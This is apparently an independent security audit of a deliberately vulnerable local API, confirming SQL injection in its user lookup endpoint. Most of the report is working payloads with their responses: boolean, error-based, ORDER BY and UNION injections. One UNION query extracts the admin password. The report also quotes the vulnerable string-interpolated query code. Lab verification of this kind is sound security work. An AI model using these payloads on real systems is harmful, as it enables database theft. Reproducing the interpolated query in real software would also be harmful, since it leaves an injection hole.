# H6 Independent Audit — SQL injection on GET /users/v1/{username}

**Hypothesis:** User lookup interpolates the username path parameter into a raw SQL string, allowing SQL injection via GET /users/v1/{username}.  
**Class:** sqli  
**Auditor method:** independent live probes against `http://localhost:5300` (no verifier evidence consulted)  
**Verdict:** audited-confirmed

## Success criteria (defined before testing)

1. **Boolean differential:** A non-existent username plus always-true SQL predicate must return 200 with user data; always-false must return 404.
2. **Error-based:** A broken quote must surface a SQL/database error that reflects the injected string in the query.
3. **Structural control:** ORDER BY / UNION must demonstrate the server executes attacker-controlled SQL (column-count fingerprint and/or data extraction).

## Baseline

```http
GET /users/v1/name1
→ 200 {"username": "name1", "email": "mail1@mail.com"}

GET /users/v1/nonexistent_user_xyz
→ 404 { "status": "fail", "message": "User not found"}
```

## Probe A — Boolean-based (independent marker)

```http
GET /users/v1/zz_audit_false'%20AND%20'1'%3D'2
→ 404 User not found

GET /users/v1/zz_audit_true'%20OR%20'1'%3D'1
→ 200 {"username": "name1", "email": "mail1@mail.com"}

GET /users/v1/'%20OR%20username%3D'admin'--
→ 200 {"username": "admin", "email": "admin@mail.com"}
```

Interpretation: Path segment is closed as a string and attacker SQL is executed. A username that does not exist still returns a row when `OR '1'='1` is injected; filtering to `admin` via injected WHERE clause returns the admin account.

Also confirmed earlier with marker `audit_h6_1785711404`:

```http
GET /users/v1/nosuchuser_audit_h6_1785711404'%20OR%20'1'%3D'1
→ 200 {"username": "name1", "email": "mail1@mail.com"}

GET /users/v1/name1'%20AND%20'1'%3D'2
→ 404 User not found
```

## Probe B — Error-based (quote break)

```http
GET /users/v1/name1'
→ 500 sqlalchemy.exc.OperationalError / sqlite3.OperationalError
   unrecognized token: "'name1''"
   [SQL: SELECT * FROM users WHERE username = 'name1'']
```

The reflected SQL proves the path parameter is concatenated into a single-quoted string literal with no parameterization.

## Probe C — ORDER BY column fingerprint

```http
GET /users/v1/x'%20ORDER%20BY%20{1..5}--  → 404 (valid SQL, no row)
GET /users/v1/x'%20ORDER%20BY%206--
→ 500: 1st ORDER BY term out of range - should be between 1 and 5
```

Confirms five-column result set and that ORDER BY is attacker-controllable inside the executed statement.

## Probe D — UNION (structural + data extraction)

```http
GET /users/v1/'%20UNION%20SELECT%20null,null,null,null,null--
→ 200 {"username": "None", "email": "None"}

GET /users/v1/'%20UNION%20SELECT%20null,password,null,email,null%20FROM%20users%20WHERE%20username%3D'admin'--
→ 200 {"username": "pass1", "email": "admin@mail.com"}
```

Read-only UNION maps column 2 → response `username` and column 4 → `email`, extracting the admin password hash/value (`pass1`) without mutating the database.

Mismatched UNION column counts returned 500 with the full constructed SQL, e.g.:

`SELECT * FROM users WHERE username = '' UNION SELECT username,email FROM users--'`

## Independent source corroboration (targets/vampi, not verifier notes)

`models/user_model.py` — `User.get_user`:

```python
user_query = f"SELECT * FROM users WHERE username = '{username}'"
query = db.session.execute(text(user_query))
ret = query.fetchone()
if ret:
    fin_query = '{"username": "%s", "email": "%s"}' % (ret[1], ret[3])
```

`api_views/users.py` — `get_by_username` passes the path parameter straight into `User.get_user(username)`.

This matches live behavior exactly (string interpolation → SQLite execute → map ret[1]/ret[3] into JSON).

## Conclusion

SQL injection on `GET /users/v1/{username}` is independently reproducible via boolean, error-based, ORDER BY, and UNION techniques. Finding **audited-confirmed**.
